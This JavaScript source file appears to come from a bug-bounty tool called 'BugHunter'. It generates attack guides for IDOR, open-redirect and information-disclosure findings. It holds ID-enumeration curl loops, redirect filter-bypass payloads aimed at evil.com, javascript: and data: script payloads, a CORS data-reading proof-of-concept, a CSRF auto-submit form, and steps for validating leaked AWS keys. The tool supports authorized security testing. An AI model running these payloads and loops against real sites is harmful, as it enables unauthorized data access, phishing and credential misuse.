// ============================================================
// BugHunter - Attack Guides Engine
// Generates contextual attack steps, payloads, and commands
// based on finding category and specific details
// ============================================================

const AttackGuides = {

  // ============================================================
  // IDOR Attack Guide
  // ============================================================
  generateIDORGuide(finding) {
    const d = finding.detail || {};
    const url = finding.url || '';
    let parsedUrl;
    try { parsedUrl = new URL(url); } catch { parsedUrl = null; }

    const idValue = d.id_value || d.field_value || d.param_value || '';
    const idLocation = d.id_location || d.field_name || 'unknown';
    const method = d.method || d.form_method || 'GET';
    const paramName = d.param_name || d.field_name || '';

    // --- URL Breakdown ---
    const urlBreakdown = this._buildURLBreakdown(parsedUrl, finding);

    // --- Parameters Table ---
    const paramsTable = this._buildParamsTable(parsedUrl, finding, 'idor');

    // --- Attack Steps ---
    const steps = [];

    steps.push({
      title: 'Create two test accounts',
      desc: 'Register or obtain credentials for two separate user accounts (User A and User B). This is essential to prove cross-account access.'
    });

    if (idLocation === 'path' || idLocation === 'query') {
      const nextId = /^\d+$/.test(idValue) ? String(Number(idValue) + 1) : '[OTHER_USER_ID]';
      steps.push({
        title: 'Capture the request as User A',
        desc: `Login as User A and navigate to trigger this request. Note your ID: <code>${idValue}</code>. Open DevTools Network tab to capture the full request with cookies/headers.`
      });
      steps.push({
        title: 'Switch to User B and replay',
        desc: `Login as User B. Replay the captured request but keep User B's session cookies. Change the ID from <code>${idValue}</code> to <code>${nextId}</code> (User A's ID). If User B can see User A's data, IDOR confirmed.`
      });
      steps.push({
        title: 'Test boundary values',
        desc: `Try ID <code>0</code>, <code>1</code>, <code>-1</code>, <code>99999999</code>, and the admin's ID (often <code>1</code>). Also test sequential IDs: <code>${idValue}</code> → <code>${Number(idValue) - 1}</code>, <code>${Number(idValue) + 1}</code>, <code>${Number(idValue) + 2}</code>.`
      });
    } else if (idLocation === 'uuid') {
      steps.push({
        title: 'Determine UUID version',
        desc: `Check the UUID: <code>${idValue}</code>. UUID v1 contains a timestamp and MAC address — these are sequential and predictable. UUID v4 is random and harder to guess.`
      });
      steps.push({
        title: 'Harvest UUIDs from other endpoints',
        desc: 'Look for API endpoints that leak other users\' UUIDs: user listings, search results, comments, shared content, or public profiles. Feed harvested UUIDs into this endpoint.'
      });
      steps.push({
        title: 'Replay with another user\'s UUID',
        desc: `Replace <code>${idValue.substring(0, 20)}...</code> with another user's UUID and check if you can access their data.`
      });
    } else if (idLocation === 'hash') {
      steps.push({
        title: 'Identify the hash algorithm',
        desc: `The hash <code>${idValue.substring(0, 16)}...</code> is ${idValue.length === 32 ? 'MD5 (32 chars)' : idValue.length === 40 ? 'SHA-1 (40 chars)' : idValue.length === 64 ? 'SHA-256 (64 chars)' : 'unknown length'}. Try computing hashes of sequential IDs: MD5("1"), MD5("2"), etc.`
      });
      steps.push({
        title: 'Test predictable inputs',
        desc: 'Generate hashes of: sequential numbers (1, 2, 3...), email addresses, usernames, timestamps. If the hash input is predictable, you can enumerate all resources.'
      });
    } else {
      steps.push({
        title: 'Intercept the form submission',
        desc: `Use Burp Suite or DevTools to intercept the form. Modify the hidden field <code>${paramName}=${idValue}</code> before it\'s sent. Change to another user\'s ID.`
      });
      steps.push({
        title: 'Check authorization',
        desc: 'Submit the modified request. If the server processes it for the other user without returning 403, the IDOR is confirmed.'
      });
    }

    steps.push({
      title: 'Verify impact and document',
      desc: 'Document exactly what data is exposed or what actions can be performed. Can you read? Write? Delete? Rate impact: read-only IDOR = Medium, write/delete IDOR = High/Critical.'
    });

    // --- Payloads ---
    const payloads = [];
    if (/^\d+$/.test(idValue)) {
      payloads.push({
        label: 'Sequential IDs to try',
        items: [
          `${Number(idValue) - 2}`,
          `${Number(idValue) - 1}`,
          `${Number(idValue) + 1}`,
          `${Number(idValue) + 2}`,
          '0', '1', '-1', '99999999'
        ]
      });
    }
    if (paramName) {
      payloads.push({
        label: 'Parameter manipulation',
        items: [
          `${paramName}=${Number(idValue) + 1}`,
          `${paramName}=0`,
          `${paramName}=1`,
          `${paramName}[]=1`,
          `${paramName}=1 OR 1=1`,
          `${paramName}=*`,
        ]
      });
    }

    // --- cURL Commands ---
    const curlCommands = [];
    if (parsedUrl) {
      const baseUrl = `${parsedUrl.origin}${parsedUrl.pathname}`;
      if (idLocation === 'path' && /^\d+$/.test(idValue)) {
        const modifiedPath = parsedUrl.pathname.replace(idValue, String(Number(idValue) + 1));
        curlCommands.push({
          label: 'Test with incremented ID',
          cmd: `curl -s -o /dev/null -w "%{http_code}" \\\n  -b "session=YOUR_SESSION_COOKIE" \\\n  "${parsedUrl.origin}${modifiedPath}${parsedUrl.search}"`
        });
        curlCommands.push({
          label: 'Enumerate IDs (loop)',
          cmd: `for i in $(seq ${Math.max(1, Number(idValue) - 5)} ${Number(idValue) + 5}); do\n  echo -n "ID=$i → HTTP "\n  curl -s -o /dev/null -w "%{http_code}\\n" \\\n    -b "session=YOUR_SESSION_COOKIE" \\\n    "${parsedUrl.origin}${parsedUrl.pathname.replace(idValue, '$i')}${parsedUrl.search}"\n  sleep 0.3\ndone`
        });
      } else if (paramName && /^\d+$/.test(idValue)) {
        curlCommands.push({
          label: 'Test with incremented ID',
          cmd: `curl -s -o /dev/null -w "%{http_code}" \\\n  -b "session=YOUR_SESSION_COOKIE" \\\n  "${baseUrl}?${paramName}=${Number(idValue) + 1}"`
        });
        curlCommands.push({
          label: 'Enumerate IDs (loop)',
          cmd: `for i in $(seq 1 20); do\n  echo -n "ID=$i → HTTP "\n  curl -s -o /dev/null -w "%{http_code}\\n" \\\n    -b "session=YOUR_SESSION_COOKIE" \\\n    "${baseUrl}?${paramName}=$i"\n  sleep 0.3\ndone`
        });
      }
      curlCommands.push({
        label: 'Full response (verbose)',
        cmd: `curl -v \\\n  -b "session=YOUR_SESSION_COOKIE" \\\n  "${url}"`
      });
    }

    // --- Impact ---
    const impact = {
      title: 'Potential Impact',
      type: 'danger',
      items: [
        'Unauthorized access to other users\' personal data',
        'View/modify/delete other users\' resources',
        'Account takeover if sensitive fields can be changed',
        'Data breach affecting all users with predictable IDs',
        'Privilege escalation if admin resources are accessible'
      ]
    };

    const successIndicators = {
      title: 'How to Confirm the Bug',
      type: 'success',
      items: [
        'HTTP 200 with another user\'s data (not your own)',
        'Response body contains different user\'s PII/content',
        'Successful state change (edit/delete) on another user\'s resource',
        'No 401/403 when accessing other user\'s ID with your session'
      ]
    };

    return { urlBreakdown, paramsTable, steps, payloads, curlCommands, impact, successIndicators };
  },

  // ============================================================
  // Open Redirect Attack Guide
  // ============================================================
  generateRedirectGuide(finding) {
    const d = finding.detail || {};
    const url = finding.url || '';
    let parsedUrl;
    try { parsedUrl = new URL(url); } catch { parsedUrl = null; }

    const paramName = d.param_name || '';
    const paramValue = d.param_value || '';

    const urlBreakdown = this._buildURLBreakdown(parsedUrl, finding);
    const paramsTable = this._buildParamsTable(parsedUrl, finding, 'redirect');

    // --- Attack Steps ---
    const steps = [
      {
        title: 'Identify the redirect parameter',
        desc: `The parameter <code>${paramName}</code> currently has value <code>${paramValue.substring(0, 60)}${paramValue.length > 60 ? '...' : ''}</code>. This parameter controls where the browser redirects after the action.`
      },
      {
        title: 'Test with an external domain',
        desc: `Replace the value with <code>https://evil.com</code>. Navigate to the full URL and check if the browser redirects to evil.com. If it does without any warning, it's an open redirect.`
      },
      {
        title: 'Try bypass techniques',
        desc: 'If the basic payload is blocked, try the bypass payloads below. Many apps only check for "http" at the start or do simple domain matching that can be tricked.'
      },
      {
        title: 'Chain with other attacks',
        desc: 'Open redirects amplify phishing (trusted domain → evil site), bypass OAuth redirect_uri validation, steal tokens via Referer header, or chain with SSRF. Mention chaining potential in your report.'
      },
      {
        title: 'Document for report',
        desc: 'Screenshot the trusted URL in the address bar, then the redirect to your controlled domain. Show the full HTTP flow (302 → external). Note any sensitive tokens in the redirect URL.'
      }
    ];

    // --- Payloads ---
    const baseUrl = parsedUrl ? `${parsedUrl.origin}${parsedUrl.pathname}` : url.split('?')[0];
    const payloads = [
      {
        label: 'Basic redirects',
        items: [
          `${paramName}=https://evil.com`,
          `${paramName}=//evil.com`,
          `${paramName}=http://evil.com`,
          `${paramName}=/\\evil.com`,
        ]
      },
      {
        label: 'Filter bypass — encoding tricks',
        items: [
          `${paramName}=https://evil.com%00.trusted.com`,
          `${paramName}=https://evil.com%23.trusted.com`,
          `${paramName}=https://trusted.com@evil.com`,
          `${paramName}=https://evil.com#trusted.com`,
          `${paramName}=https://evil.com?.trusted.com`,
          `${paramName}=/%0d/evil.com`,
          `${paramName}=//%2fevil.com`,
        ]
      },
      {
        label: 'Filter bypass — protocol tricks',
        items: [
          `${paramName}=//evil.com/%2f..`,
          `${paramName}=///evil.com`,
          `${paramName}=////evil.com`,
          `${paramName}=\\/\\/evil.com`,
          `${paramName}=javascript:alert(document.domain)//`,
          `${paramName}=data:text/html,<script>alert(1)</script>`,
        ]
      },
      {
        label: 'Filter bypass — subdomain tricks',
        items: [
          `${paramName}=https://trusted.com.evil.com`,
          `${paramName}=https://evil-trusted.com`,
          `${paramName}=https://trustedcom.evil.com`,
        ]
      }
    ];

    // --- cURL ---
    const curlCommands = [];
    if (parsedUrl) {
      curlCommands.push({
        label: 'Test redirect (follow)',
        cmd: `curl -Ls -o /dev/null -w "Final URL: %{url_effective}\\nRedirect chain: %{redirect_url}\\n" \\\n  "${baseUrl}?${paramName}=https://evil.com"`
      });
      curlCommands.push({
        label: 'Show redirect headers (don\'t follow)',
        cmd: `curl -sI \\\n  "${baseUrl}?${paramName}=https://evil.com" \\\n  | grep -i "location\\|HTTP/"`
      });
      curlCommands.push({
        label: 'Batch test payloads',
        cmd: `payloads=(\n  "https://evil.com"\n  "//evil.com"\n  "/\\\\evil.com"\n  "https://trusted.com@evil.com"\n  "https://evil.com%23.trusted.com"\n)\nfor p in "\${payloads[@]}"; do\n  echo -n "Payload: $p → "\n  curl -sI "${baseUrl}?${paramName}=$p" | grep -i "^location:" || echo "(no redirect)"\n  sleep 0.3\ndone`
      });
    }

    const impact = {
      title: 'Potential Impact',
      type: 'danger',
      items: [
        'Phishing — redirect users from trusted domain to attacker-controlled site',
        'OAuth token theft — bypass redirect_uri validation to steal auth codes',
        'Token leakage via Referer header when redirecting to external site',
        'Chain with SSRF for internal network access',
        'Bypass URL-based security controls and WAF rules'
      ]
    };

    const successIndicators = {
      title: 'How to Confirm the Bug',
      type: 'success',
      items: [
        'Browser actually redirects to your controlled external domain',
        'HTTP 301/302/307/308 response with Location header pointing to your domain',
        'JavaScript-based redirect (check page source for window.location)',
        'Meta refresh tag redirect to external URL'
      ]
    };

    return { urlBreakdown, paramsTable, steps, payloads, curlCommands, impact, successIndicators };
  },

  // ============================================================
  // Info Disclosure Attack Guide
  // ============================================================
  generateInfoDisclosureGuide(finding) {
    const d = finding.detail || {};
    const url = finding.url || '';
    let parsedUrl;
    try { parsedUrl = new URL(url); } catch { parsedUrl = null; }

    const urlBreakdown = this._buildURLBreakdown(parsedUrl, finding);
    const paramsTable = this._buildParamsTable(parsedUrl, finding, 'info');

    const title = finding.title || '';
    const isHeader = title.includes('header') || title.includes('Header') || d.header;
    const isMissingSec = title.includes('Missing');
    const isCORS = title.includes('CORS');
    const isSecret = title.includes('API key') || title.includes('token') || title.includes('password') || title.includes('Secret') || title.includes('credential') || title.includes('Private key') || title.includes('connection string');
    const isPath = title.includes('path') || title.includes('Path') || d.path;
    const isComment = title.includes('comment') || title.includes('Comment');
    const isCSRF = title.includes('CSRF');
    const isEndpoint = title.includes('endpoint') || title.includes('Endpoint');
    const isDebug = title.includes('Debug') || title.includes('debug') || title.includes('Stack trace');

    let steps = [];
    let payloads = [];
    let curlCommands = [];

    // Contextual steps based on finding sub-type
    if (isSecret) {
      steps = [
        { title: 'Extract the credential', desc: `Copy the exposed value: <code>${(d.matched || d.value || '').substring(0, 60)}...</code>. Identify the service it belongs to (AWS, Stripe, OpenAI, database, etc.).` },
        { title: 'Validate the credential', desc: 'Test if the credential is active. For API keys, make a simple API call. For database strings, attempt a connection (in authorized scope only). For AWS keys, use <code>aws sts get-caller-identity</code>.' },
        { title: 'Determine the scope of access', desc: 'What permissions does this credential grant? Read-only? Admin? Can it access production data? This determines severity: a read-only key to a test env = Low, an admin key to production = Critical.' },
        { title: 'Check source of exposure', desc: 'Is this in client-side JS? An HTML comment? A config file? Note the exact location — this helps the developer fix it.' },
        { title: 'Report with impact proof', desc: 'Show the credential (partially redacted), where you found it, that it\'s active, and what you could access with it. Do NOT use it beyond proving it works.' }
      ];
      curlCommands.push({
        label: 'AWS key validation (if AWS)',
        cmd: `AWS_ACCESS_KEY_ID="AKIA..." \\\nAWS_SECRET_ACCESS_KEY="..." \\\n  aws sts get-caller-identity`
      });
    } else if (isCORS) {
      steps = [
        { title: 'Verify the CORS configuration', desc: `The server returns <code>${d.header}: ${d.value}</code>. This means any website can make cross-origin requests and read the response.` },
        { title: 'Test with credentials', desc: 'Create a simple HTML page on your server that makes a <code>fetch()</code> request with <code>credentials: "include"</code>. If the response includes user data, it\'s exploitable.' },
        { title: 'Build a PoC exploit page', desc: 'Create a page that: (1) Makes authenticated cross-origin requests, (2) Reads the response, (3) Exfiltrates the data. This proves an attacker could steal data from logged-in users.' },
        { title: 'Test origin reflection', desc: 'Send requests with different Origin headers. Some servers reflect any Origin back, which is equally dangerous. Check if <code>Origin: https://evil.com</code> gets reflected in <code>Access-Control-Allow-Origin</code>.' }
      ];
      payloads = [{
        label: 'PoC HTML page',
        items: [
          `<script>fetch("${url}",{credentials:"include"}).then(r=>r.text()).then(d=>document.write(d))</script>`,
        ]
      }];
      curlCommands.push({
        label: 'Test origin reflection',
        cmd: `curl -sI \\\n  -H "Origin: https://evil.com" \\\n  "${url}" \\\n  | grep -i "access-control"`
      });
      curlCommands.push({
        label: 'Test null origin',
        cmd: `curl -sI \\\n  -H "Origin: null" \\\n  "${url}" \\\n  | grep -i "access-control"`
      });
    } else if (isMissingSec) {
      steps = [
        { title: 'Document the missing header', desc: `The response is missing <code>${d.missing_header}</code>. This weakens the application\'s defense-in-depth.` },
        { title: 'Test exploitability', desc: this._getMissingHeaderExploit(d.missing_header) },
        { title: 'Check across all pages', desc: 'Verify if the header is missing site-wide or just on specific pages. Missing on all pages = systemic issue. Missing on one page = configuration error.' },
        { title: 'Report with context', desc: 'Explain what attack the missing header enables. Most programs accept missing security headers as Low/Informational findings.' }
      ];
      curlCommands.push({
        label: 'Check all security headers',
        cmd: `curl -sI "${url}" | grep -iE \\\n  "strict-transport|x-frame|x-content-type|content-security|x-xss|referrer-policy|permissions-policy"`
      });
    } else if (isCSRF) {
      steps = [
        { title: 'Inspect the form', desc: 'Open DevTools, find the form, and verify there\'s no hidden CSRF token field, no custom header requirement, and no SameSite cookie attribute.' },
        { title: 'Check for alternative CSRF protections', desc: 'The app might use: SameSite cookies (check cookie attributes), custom headers (X-Requested-With), double-submit cookie, or Referer/Origin checking.' },
        { title: 'Build a CSRF PoC', desc: 'Create an HTML page with an auto-submitting form that targets this endpoint. Host it and visit while logged in to the target.' },
        { title: 'Test state-changing impact', desc: 'What does this form do? Email change = High (account takeover). Password change = Critical. Profile update = Medium. Comment = Low.' }
      ];
      payloads = [{
        label: 'CSRF PoC template',
        items: [
          `<form action="${d.form_action || url}" method="POST" id="csrf"><input type="hidden" name="param" value="evil"></form><script>document.getElementById('csrf').submit()</script>`,
        ]
      }];
    } else if (isEndpoint) {
      steps = [
        { title: 'Map the endpoint', desc: `Found API endpoint: <code>${d.endpoint || ''}</code>. Add this to your API map and test for authentication/authorization.` },
        { title: 'Test without authentication', desc: 'Try accessing the endpoint without any session cookie or token. Many "hidden" endpoints have no auth.' },
        { title: 'Test HTTP methods', desc: 'Try GET, POST, PUT, DELETE, PATCH, OPTIONS on the endpoint. Unexpected methods may reveal additional functionality.' },
        { title: 'Fuzz parameters', desc: 'If it\'s a REST endpoint, try adding common parameters: <code>?id=1</code>, <code>?user=admin</code>, <code>?debug=true</code>, <code>?format=json</code>.' }
      ];
      curlCommands.push({
        label: 'Test without auth',
        cmd: `curl -s -w "\\nHTTP %{http_code}" "${parsedUrl ? parsedUrl.origin : ''}${d.endpoint || ''}"`
      });
      curlCommands.push({
        label: 'Test all HTTP methods',
        cmd: `for method in GET POST PUT DELETE PATCH OPTIONS; do\n  echo -n "$method → HTTP "\n  curl -s -o /dev/null -w "%{http_code}\\n" \\\n    -X $method "${parsedUrl ? parsedUrl.origin : ''}${d.endpoint || ''}"\ndone`
      });
    } else if (isDebug) {
      steps = [
        { title: 'Capture the debug information', desc: 'Save the full response including stack traces, error messages, and debug data. This often reveals: framework version, file paths, database type, and internal logic.' },
        { title: 'Extract useful intel', desc: 'Look for: internal IP addresses, file system paths, library versions (for CVE lookup), SQL queries (for SQLi), and function names (for code review).' },
        { title: 'Reproduce reliably', desc: 'Document the exact request that triggers the debug output. Is it triggered by invalid input? A specific error condition? This helps the developer fix it.' },
        { title: 'Look for debug endpoints', desc: 'If you found a debug token/link, follow it. Frameworks like Symfony/Laravel have profilers that expose enormous amounts of internal data.' }
      ];
    } else if (isHeader) {
      steps = [
        { title: 'Record the exposed header', desc: `Header <code>${d.header}: ${d.value}</code> reveals server technology. Use this for targeted vulnerability research.` },
        { title: 'Search for known CVEs', desc: `Search for CVEs affecting <code>${d.value}</code>. Check exploit databases, GitHub advisories, and vendor security bulletins for this specific version.` },
        { title: 'Fingerprint further', desc: 'Use the version info to narrow down the exact software version. Then check if known exploits exist for that version.' }
      ];
      curlCommands.push({
        label: 'Full header dump',
        cmd: `curl -sI "${url}" | head -20`
      });
    } else {
      // Generic info disclosure
      steps = [
        { title: 'Assess the exposure', desc: `"${finding.description}". Determine what sensitive information is revealed and who could access it.` },
        { title: 'Determine impact', desc: 'How could an attacker use this information? Does it enable further attacks? Does it expose PII or internal infrastructure?' },
        { title: 'Document the finding', desc: 'Screenshot the disclosure, note the URL, and describe the exact data exposed. Rate severity based on the sensitivity of the data.' }
      ];
    }

    if (parsedUrl && curlCommands.length === 0) {
      curlCommands.push({
        label: 'Fetch and inspect',
        cmd: `curl -v "${url}" 2>&1 | head -50`
      });
    }

    const impact = {
      title: 'Potential Impact',
      type: isSecret ? 'danger' : isCORS ? 'danger' : 'warn',
      items: isSecret ? [
        'Full account or service compromise via exposed credentials',
        'Unauthorized access to databases, APIs, or cloud resources',
        'Data breach if credentials access production data',
        'Lateral movement using exposed infrastructure credentials'
      ] : isCORS ? [
        'Cross-site data theft from authenticated users',
        'Session hijacking via token extraction',
        'Sensitive data exfiltration from API responses'
      ] : [
        'Technology fingerprinting enables targeted exploits',
        'Internal infrastructure details aid further attacks',
        'Exposed paths/configs may lead to deeper compromise',
        'Missing security headers weaken defense-in-depth'
      ]
    };

    const successIndicators = {
      title: 'How to Confirm the Bug',
      type: 'success',
      items: isSecret ? [
        'Credential is active and provides access to resources',
        'You can demonstrate what data/actions the credential unlocks',
        'The credential is exposed to unauthenticated users'
      ] : isCORS ? [
        'Your PoC page successfully reads cross-origin response data',
        'Authenticated requests from external origin return user data',
        'Origin header reflection is confirmed'
      ] : [
        'Sensitive information is accessible to unauthenticated users',
        'The information provides a clear advantage for further attacks',
        'Versions exposed have known CVEs'
      ]
    };

    return { urlBreakdown, paramsTable, steps, payloads, curlCommands, impact, successIndicators };
  },

  // ============================================================
  // Helpers
  // ============================================================

  _buildURLBreakdown(parsedUrl, finding) {
    if (!parsedUrl) return null;
    return {
      protocol: parsedUrl.protocol,
      host: parsedUrl.host,
      pathname: parsedUrl.pathname,
      search: parsedUrl.search,
      hash: parsedUrl.hash,
      fullUrl: finding.url
    };
  },

  _buildParamsTable(parsedUrl, finding, type) {
    if (!parsedUrl) return [];
    const params = [];
    const d = finding.detail || {};

    // URL query params
    for (const [key, value] of parsedUrl.searchParams) {
      let flag = null;
      const kl = key.toLowerCase();

      if (type === 'idor') {
        if (/^\d+$/.test(value) && (kl.includes('id') || kl === 'ref' || kl === 'num'))
          flag = { label: 'IDOR TARGET', type: 'vuln' };
      } else if (type === 'redirect') {
        const redirectNames = ['redirect','redirect_uri','redirect_url','return','return_to','return_url','next','next_url','url','goto','go','target','dest','destination','forward','continue','callback','redir','rurl'];
        if (redirectNames.includes(kl))
          flag = { label: 'REDIRECT PARAM', type: 'redir' };
      }

      params.push({ key, value, source: 'query', flag });
    }

    // Path segments with IDs
    const pathSegments = parsedUrl.pathname.split('/').filter(Boolean);
    pathSegments.forEach((seg, i) => {
      if (/^\d+$/.test(seg) && seg.length < 15) {
        params.push({
          key: `path[${i}]`,
          value: seg,
          source: 'path',
          flag: type === 'idor' ? { label: 'IDOR TARGET', type: 'vuln' } : null
        });
      }
    });

    // Hidden form fields from finding detail
    if (d.field_name && d.field_value) {
      params.push({
        key: d.field_name,
        value: d.field_value,
        source: 'form (hidden)',
        flag: { label: 'IDOR TARGET', type: 'vuln' }
      });
    }

    return params;
  },

  _getMissingHeaderExploit(headerName) {
    const exploits = {
      'x-frame-options': 'Without this header, the page can be embedded in an <iframe> on an attacker\'s site. Create a transparent iframe overlay to trick users into clicking hidden buttons (clickjacking). Test by embedding the page in an iframe on your domain.',
      'content-security-policy': 'Without CSP, any injected scripts will execute freely. If you find XSS, there\'s no CSP to block payload execution. Test by checking if inline scripts and external script sources load.',
      'strict-transport-security': 'Without HSTS, a network attacker can perform SSL stripping to downgrade HTTPS to HTTP. The user\'s browser won\'t force HTTPS connections, enabling MitM attacks.',
      'x-content-type-options': 'Without this header, browsers may MIME-sniff responses. An uploaded file with .txt extension but containing HTML/JS could be executed. Upload a file with <script> tags and see if it executes.',
      'x-xss-protection': 'The legacy XSS auditor in older browsers won\'t activate. Less important with modern browsers but still good defense-in-depth.',
      'referrer-policy': 'Without this, the full URL (including tokens, IDs in query strings) is leaked to external sites via the Referer header when users click outbound links.',
      'permissions-policy': 'Without this, embedded iframes can access sensitive browser features like camera, microphone, geolocation, etc.'
    };
    return exploits[headerName] || 'Research what specific attacks this missing header enables and test accordingly.';
  },

  // ============================================================
  // Main entry point
  // ============================================================
  generate(finding) {
    switch (finding.category) {
      case 'IDOR': return this.generateIDORGuide(finding);
      case 'Open Redirect': return this.generateRedirectGuide(finding);
      case 'Info Disclosure': return this.generateInfoDisclosureGuide(finding);
      default: return null;
    }
  }
};
